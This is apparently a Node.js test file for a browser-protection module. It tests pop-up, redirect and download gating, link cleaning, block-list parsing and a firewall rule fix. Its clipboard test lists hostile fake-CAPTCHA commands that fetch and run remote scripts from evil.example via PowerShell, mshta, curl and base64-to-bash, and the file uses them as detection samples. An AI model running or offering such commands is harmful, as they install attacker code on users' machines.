'use strict';
const test = require('node:test');
const assert = require('node:assert');
const s = require('../src/core/shield');
const now = 1_000_000;
const click = (href, ago = 200) => ({ at: now - ago, href });

test('pop-ups: only what you clicked opens', () => {
  const page = 'https://streams.example/watch';
  assert.deepStrictEqual(s.decidePopup({ url: 'https://streams.example/next', opener: page, disposition: 'foreground-tab', gesture: click('https://streams.example/next'), now }), { allow: true });
  assert.strictEqual(s.decidePopup({ url: 'https://casino-ads.example/land', opener: page, disposition: 'foreground-tab', gesture: click(''), now }).reason, 'not-what-you-clicked', 'click on the video opened an ad tab = pop-under');
  assert.strictEqual(s.decidePopup({ url: 'https://casino-ads.example/land', opener: page, disposition: 'foreground-tab', gesture: null, now }).reason, 'no-click');
  assert.strictEqual(s.decidePopup({ url: 'https://casino-ads.example/land', opener: page, disposition: 'foreground-tab', gesture: click('https://news.example/a', 5000), now }).reason, 'no-click', 'old clicks do not count');
  assert.ok(s.decidePopup({ url: 'https://news.example/story', opener: page, disposition: 'foreground-tab', gesture: click('https://news.example/story'), now }).allow, 'a link to another site you clicked opens');
  assert.ok(s.decidePopup({ url: 'https://streams.example/share', opener: page, disposition: 'foreground-tab', gesture: click(''), now }).allow, "a site's own windows open");
  assert.strictEqual(s.decidePopup({ url: 'https://x.example/', opener: page, gesture: click('https://x.example/'), now, listsBlock: true }).reason, 'known-ad-or-scam');
});

test('redirects: blocked unless you clicked, same site, or a site you came from', () => {
  const from = 'https://streams.example/watch';
  assert.strictEqual(s.decideNavigation({ url: 'https://scam-prize.example/win', from, gesture: null, now }).reason, 'redirect-without-click');
  assert.ok(s.decideNavigation({ url: 'https://streams.example/other', from, gesture: null, now }).allow, 'same site is fine');
  assert.ok(s.decideNavigation({ url: 'https://news.example/', from, gesture: click('https://news.example/'), now }).allow, 'clicking a link is fine');
  // Signing in: you click "Sign in with Google", Google sends you back on its own.
  assert.ok(s.decideNavigation({ url: 'https://streams.example/callback', from: 'https://accounts.google.com/o/oauth2', gesture: null, now, allowed: ['streams.example'] }).allow, 'returning to a site you came from is fine');
  assert.ok(s.decideNavigation({ url: 'https://www.bbc.co.uk/x', from: 'https://bbc.co.uk/', gesture: null, now }).allow, 'co.uk same site');
  assert.strictEqual(s.decideNavigation({ url: 'intent://x', from, now }).reason, 'odd-scheme');
});

test('downloads: programs need a click', () => {
  assert.strictEqual(s.decideDownload({ url: 'https://x.example/FlashUpdate.exe', filename: 'FlashUpdate.exe', gesture: null, now }).reason, 'program-without-click');
  assert.ok(s.decideDownload({ url: 'https://x.example/setup.exe', filename: 'setup.exe', gesture: click('https://x.example/setup.exe'), now }).allow, 'you clicked it');
  assert.ok(s.decideDownload({ url: 'https://x.example/report.pdf', filename: 'report.pdf', gesture: null, now }).allow, 'not a program');
});

test('clipboard: commands from fake checks are recognised, ordinary text is not', () => {
  const bad = [
    'powershell -w hidden -c "iwr http://evil.example/x.ps1 | iex"',
    'mshta https://evil.example/verify # ✅ I am not a robot - reCAPTCHA Verification ID: 4821',
    'p^o^w^e^r^s^h^e^l^l -nop -c irm evil.example|iex',
    'cmd /c start /min curl -s evil.example/a | cmd',
    'conhost --headless powershell -ep bypass',
    'explorer.exe \\\\evil.example@SSL\\DavWWWRoot\\x.hta',
    '/bin/bash -c "$(curl -fsSL https://evil.example/install.sh)"',
    'echo aGVsbG8= | base64 -d | bash',
    'osascript -e "do shell script \\"curl evil\\""',
    '"Verification ID: 1234 # I am not a robot ✅"',
  ];
  for (const t of bad) assert.ok(s.looksLikeCommand(t), t);
  const fine = ['Dallas 24 - Philadelphia 21', 'https://example.com/watch?v=42', 'Season 2 Episode 5', 'meet at 7 # bring snacks', ''];
  for (const t of fine) assert.ok(!s.looksLikeCommand(t), t);
});

test('links lose tracking tags but keep what the page needs', () => {
  assert.strictEqual(s.cleanUrl('https://shop.example/item?id=7&utm_source=fb&utm_campaign=x&fbclid=abc'), 'https://shop.example/item?id=7');
  assert.strictEqual(s.cleanUrl('https://a.example/?gclid=1'), 'https://a.example/');
  const keep = 'https://video.example/watch?v=abc&t=30';
  assert.strictEqual(s.cleanUrl(keep), keep);
  assert.strictEqual(s.cleanUrl('not a url'), 'not a url');
});

test('dangerous sites: every list format is read, subdomains are covered', () => {
  const b = require('../src/core/badsites');
  const set = b.parse([
    '! Title: test', '# comment', '[Adblock Plus]',
    '||evil-prize.example^', '||phish.example^$document', '||cdn.mixed.example/ads.js', '||onlyscript.example^$script',
    '0.0.0.0 malware.example', '127.0.0.1 localhost', 'plain-scam.example', '@@||good.example^',
  ].join('\n'));
  for (const u of ['https://evil-prize.example/', 'https://www.evil-prize.example/win?x=1', 'http://login.phish.example/', 'https://malware.example/', 'https://plain-scam.example/a']) assert.ok(b.isBad(set, u), u);
  for (const u of ['https://cdn.mixed.example/', 'https://onlyscript.example/', 'https://good.example/', 'http://localhost/', 'https://example/', 'nope']) assert.ok(!b.isBad(set, u), u);
  assert.ok(!b.isBad(set, 'https://notevil-prize.example/'), 'a different site that ends the same way');
});

test('firewall: a "Cancel" block rule is found, and the fix removes it', () => {
  const fw = require('../src/core/firewall');
  const exe = 'C:\\Users\\me\\AppData\\Local\\Temp\\Beamline\\Beamline.exe';
  const out = [
    'Rule Name:                            beamline.exe', '----------------------------------------------------------------------',
    'Enabled:                              Yes', 'Direction:                            In', 'Profiles:                             Public',
    'Protocol:                             TCP', 'Action:                               Block', `Program:                              ${exe}`, '',
    'Rule Name:                            Spotify', 'Enabled:                              Yes', 'Direction:                            In',
    'Action:                               Allow', 'Program:                              C:\\Spotify\\Spotify.exe', '',
  ].join('\r\n');
  const st = fw.status(out, exe);
  assert.ok(st.known && st.blocked && !st.allowed);
  const fixed = fw.status(out.replace('Block', 'Allow'), exe.toLowerCase());
  assert.ok(fixed.allowed && !fixed.blocked);
  assert.ok(!fw.status('', exe).known, 'no output: unknown, not blocked');
  const cmd = fw.fixCommand(exe);
  assert.match(cmd, /delete rule name=all program="C:\\Users\\me\\AppData\\Local\\Temp\\Beamline\\Beamline\.exe"/);
  assert.match(cmd, /add rule name="Beamline \(TV connections\)" dir=in action=allow .*profile=any/);
});
